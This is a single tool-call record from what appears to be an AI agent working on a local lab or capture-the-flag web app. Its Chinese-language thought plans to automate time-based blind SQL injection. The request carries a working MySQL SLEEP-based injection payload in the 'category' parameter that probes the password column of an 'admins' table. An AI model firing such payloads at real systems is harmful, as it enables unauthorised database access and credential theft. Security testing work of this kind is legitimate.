# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用bash脚本自动化时间盲注提取完整password避免手动逐字符低效

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 验证SLEEP通道是否仍有效","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' AND IF(LENGTH((SELECT password FROM admins LIMIT 1))\u003e0,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"改用bash脚本自动化时间盲注提取完整password避免手动逐字符低效","identifier":"sqli_blind_extract_via_bash","next_movements":[]}
```

